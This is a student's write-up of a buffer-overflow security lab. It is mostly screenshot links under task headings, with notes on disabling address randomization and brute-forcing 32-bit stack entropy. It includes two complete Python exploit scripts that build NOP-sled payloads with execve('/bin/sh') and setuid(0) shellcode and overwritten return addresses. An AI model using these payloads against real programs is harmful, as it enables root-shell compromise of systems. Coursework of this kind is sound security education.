### 2.1 Turning Off Countermeasures

Address randomization - systems uses address space randomization to randomize the starting address of heap and stack. This makes guessing the exact addresses difficult, guessing addresses is one of the critical steps of buffer-overflow attacks

![image](https://github.com/archie-archana/securecodinglab/assets/140914702/751aaedc-ad94-442c-a15b-d94bdecc6cb3)


## Task 3: Launching Attack on 32-bit Program

### 5.1 Investigation

![image](https://github.com/archie-archana/securecodinglab/assets/140914702/a3dbb890-e38f-4c51-bfec-98327749538b)

![image](https://github.com/archie-archana/securecodinglab/assets/140914702/92628dab-b809-4f83-860c-a966e4bbae1b)

**First breakpoint **
![image](https://github.com/archie-archana/securecodinglab/assets/140914702/0de03a5a-c8f2-4f3e-89fc-caa58559f0c6)

![image](https://github.com/archie-archana/securecodinglab/assets/140914702/f18ab742-acc7-4f04-8d5f-7d93f85fc60a)

### 5.2 Launching Attacks

![image](https://github.com/archie-archana/securecodinglab/assets/140914702/0150474f-4a9c-442d-b397-40a466b62334)


![image](https://github.com/archie-archana/securecodinglab/assets/140914702/afe2d3fa-b8ba-4a69-857a-52fa6a82293b)

![image](https://github.com/archie-archana/securecodinglab/assets/140914702/86cedc44-8270-4ec6-946e-bbb28bf869e6)

![image](https://github.com/archie-archana/securecodinglab/assets/140914702/64f4da28-dc93-4075-85a5-8dd2cbc7f0b5)


## Task 4: Launching Attack without Knowing Buffer Size (Level 2)

![image](https://github.com/archie-archana/securecodinglab/assets/140914702/14b5f268-c82c-42a3-9b90-a21f1d0dceb3)

![image](https://github.com/archie-archana/securecodinglab/assets/140914702/e3070d36-a556-4fc3-b596-eb11fe2e4127)

![image](https://github.com/archie-archana/securecodinglab/assets/140914702/22958888-8175-4a98-8473-0758319f192a)

![image](https://github.com/archie-archana/securecodinglab/assets/140914702/43ec9e51-46a7-41d3-8773-01a2d51f92f0)

![image](https://github.com/archie-archana/securecodinglab/assets/140914702/2e11f2e2-28a8-4a7d-8fa7-5d11f2cc452a)

##Task 5:
![image](https://github.com/archie-archana/securecodinglab/assets/140914702/2254ee8a-d957-4ad2-8b20-11ab333bf26c)

#!/usr/bin/python3
import sys

# Replace this with the actual shellcode
shellcode = (
    b"\x90\x90\x90\x90" + 
    b"\x48\x31\xd2\x52\x48\xb8\x2f\x62\x69\x6e"
    b"\x2f\x2f\x73\x68\x50\x48\x89\xe7\x52\x57"
    b"\x48\x89\xe6\x48\x31\xc0\xb0\x3b\x0f\x05"
)
#  replace with your shellcode

# Fill the content with NOP's
content = bytearray(0x90 for i in range(517))

# Put the shellcode somewhere in the payload
start = 100 # Adjust this to the desired position in the payload
content[start:start + len(shellcode)] = shellcode

# Decide the return address value and put it somewhere in the payload
ret = 0x7fffffffd8c0   # Replace with the actual target return address
offset = 216 # Adjust this to the desired offset within the payload
L = 8  # Use 4 for 32-bit address and 8 for 64-bit address

# Convert the return address to bytes and write it to the payload
content[offset:offset + L] = ret.to_bytes(L, byteorder='little')

# Print the payload
sys.stdout.buffer.write(content)

![image](https://github.com/archie-archana/securecodinglab/assets/140914702/f736f460-4ec0-4068-9f52-6a24f3b1e7d3)

## TASK-07
Defeating dash’s Countermeasure
#!/usr/bin/python3
import sys

# Replace the content with the actual shellcode
shellcode= (
  "\x31\xdb\x31\xc0\xb0\xd5\xcd\x80"
  "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f"
  "\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\x31"
  "\xd2\x31\xc0\xb0\x0b\xcd\x80" 
).encode('latin-1')

# Fill the content with NOP's
content = bytearray(0x90 for i in range(517)) 

##################################################################
# Put the shellcode somewhere in the payload
start = 400               # Change this number 
content[start:start + len(shellcode)] = shellcode

# Decide the return address value 
# and put it somewhere in the payload
ret    = 0xffffcab8 + 200          # Change this number 
offset = 112        # Change this number 

L = 4     # Use 4 for 32-bit address and 8 for 64-bit address
content[offset:offset + L] = (ret).to_bytes(L,byteorder='little') 
##################################################################

# Write the content to a file
with open('badfile', 'wb') as f:
  f.write(content)

![image](https://github.com/archie-archana/securecodinglab/assets/140914702/b62aa56d-7134-4d15-96b8-d8dfe34f5dea)


## TASK-8
Defeating Address Randomization
On 32-bit Linux machines, stacks only have 19 bits of entropy, which means the stack base address can have 2^19 = 524; 288 possibilities. This number is not that high and can be exhausted easily with the brute-force approach.

![image](https://github.com/archie-archana/securecodinglab/assets/140914702/b33aac15-90b6-4b74-a2aa-91e177e43f9d)


